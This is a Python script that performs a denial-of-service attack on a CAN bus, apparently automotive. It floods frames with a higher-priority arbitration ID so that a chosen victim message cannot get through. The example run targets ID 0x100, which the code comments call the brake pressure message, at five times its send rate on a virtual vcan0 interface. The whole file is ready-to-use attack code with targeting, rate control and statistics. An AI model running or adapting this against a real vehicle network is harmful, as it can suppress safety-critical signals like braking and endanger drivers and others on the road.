import can
import time
import threading
import logging
from dataclasses import dataclass

logging.basicConfig(
    level=logging.INFO,
    format='%(asctime)s - %(name)s - %(levelname)s - %(message)s'
)
logger = logging.getLogger(__name__)

@dataclass
class TargetedAttackConfig:
    """Configuration for targeted priority attack"""
    target_id: int  # The victim message ID to disrupt
    attack_id_offset: int = -1  # Offset from target (negative = higher priority)
    target_period_ms: float = 10.0  # Expected period of target message
    attack_multiplier: float = 2.0  # Send N times more than target
    data_length: int = 8
    duration: float = 60.0

class TargetedPriorityAttack:
    """Surgical attack targeting specific message ID"""
    
    def __init__(self, bus: can.Bus, config: TargetedAttackConfig):
        self.bus = bus
        self.config = config
        self.running = False
        self.attack_thread = None
        self.messages_sent = 0
        self.start_time = 0
        self.stop_time = 0
        
        # Calculate attack ID (ensure it's higher priority = lower numerical value)
        self.attack_id = max(0, config.target_id + config.attack_id_offset)
        
        # Calculate attack rate
        target_rate = 1000.0 / config.target_period_ms  # Convert to msg/s
        self.attack_rate = target_rate * config.attack_multiplier
        
        logger.info(f"Targeted attack configuration:")
        logger.info(f"  Target ID: 0x{config.target_id:03X}")
        logger.info(f"  Attack ID: 0x{self.attack_id:03X} (priority: {'HIGHER' if self.attack_id < config.target_id else 'LOWER'})")
        logger.info(f"  Target period: {config.target_period_ms} ms")
        logger.info(f"  Attack rate: {self.attack_rate:.2f} msg/s (multiplier: {config.attack_multiplier}x)")
    
    def _attack_loop(self):
        """Execute targeted flooding"""
        inter_message_delay = 1.0 / self.attack_rate
        
        logger.info(f"Starting targeted attack on ID 0x{self.config.target_id:03X}")
        
        # Pattern: increment counter in first two bytes
        counter = 0
        
        while self.running and (time.time() - self.start_time) < self.config.duration:
            try:
                data = [
                    counter & 0xFF,
                    (counter >> 8) & 0xFF,
                    0xDE, 0xAD,  # Marker bytes
                    0xBE, 0xEF,
                    0xCA, 0xFE
                ]
                
                msg = can.Message(
                    arbitration_id=self.attack_id,
                    data=data[:self.config.data_length],
                    is_extended_id=False
                )
                
                self.bus.send(msg)
                self.messages_sent += 1
                counter += 1
                
                if self.messages_sent % 500 == 0:
                    elapsed = time.time() - self.start_time
                    actual_rate = self.messages_sent / elapsed
                    logger.info(f"Sent {self.messages_sent} attack messages, "
                              f"rate: {actual_rate:.1f} msg/s")
                
                time.sleep(inter_message_delay)
                
            except can.CanError as e:
                logger.error(f"CAN error: {e}")
                time.sleep(0.001)
    
    def start(self):
        """Start the attack"""
        if not self.running:
            self.running = True
            self.messages_sent = 0
            self.start_time = time.time()
            
            self.attack_thread = threading.Thread(target=self._attack_loop, daemon=True)
            self.attack_thread.start()
    
    def stop(self):
        """Stop the attack"""
        if self.running:
            self.running = False
            self.stop_time = time.time()
            
            if self.attack_thread:
                self.attack_thread.join(timeout=2.0)
            
            duration = self.stop_time - self.start_time
            avg_rate = self.messages_sent / duration if duration > 0 else 0
            
            logger.info(f"Targeted attack stopped after {duration:.2f} seconds")
            logger.info(f"Total messages: {self.messages_sent}")
            logger.info(f"Average rate: {avg_rate:.1f} msg/s")
    
    def get_statistics(self) -> dict:
        """Get attack statistics"""
        if self.start_time == 0:
            return {}
        
        end_time = self.stop_time if self.stop_time > 0 else time.time()
        duration = end_time - self.start_time
        
        return {
            'target_id': self.config.target_id,
            'attack_id': self.attack_id,
            'priority_relationship': 'higher' if self.attack_id < self.config.target_id else 'lower',
            'messages_sent': self.messages_sent,
            'duration_seconds': duration,
            'average_rate': self.messages_sent / duration if duration > 0 else 0,
            'target_rate': 1000.0 / self.config.target_period_ms,
            'attack_multiplier': self.config.attack_multiplier
        }

# Test execution
if __name__ == "__main__":
    bus = can.interface.Bus(channel='vcan0', bustype='socketcan')
    
    # Target a specific critical message (e.g., brake pressure at 0x100)
    config = TargetedAttackConfig(
        target_id=0x100,  # Brake pressure message
        attack_id_offset=-16,  # Use ID 0x0F0 (higher priority)
        target_period_ms=10.0,  # Target sends every 10ms
        attack_multiplier=5.0,  # Send 5x as many messages
        data_length=8,
        duration=30.0
    )
    
    attack = TargetedPriorityAttack(bus, config)
    
    try:
        attack.start()
        time.sleep(config.duration + 1)
    except KeyboardInterrupt:
        logger.info("Interrupted by user")
    finally:
        attack.stop()
        stats = attack.get_statistics()
        
        logger.info("\n" + "=" * 80)
        logger.info("TARGETED ATTACK STATISTICS")
        logger.info("=" * 80)
        for key, value in stats.items():
            logger.info(f"{key}: {value}")
        
        bus.shutdown()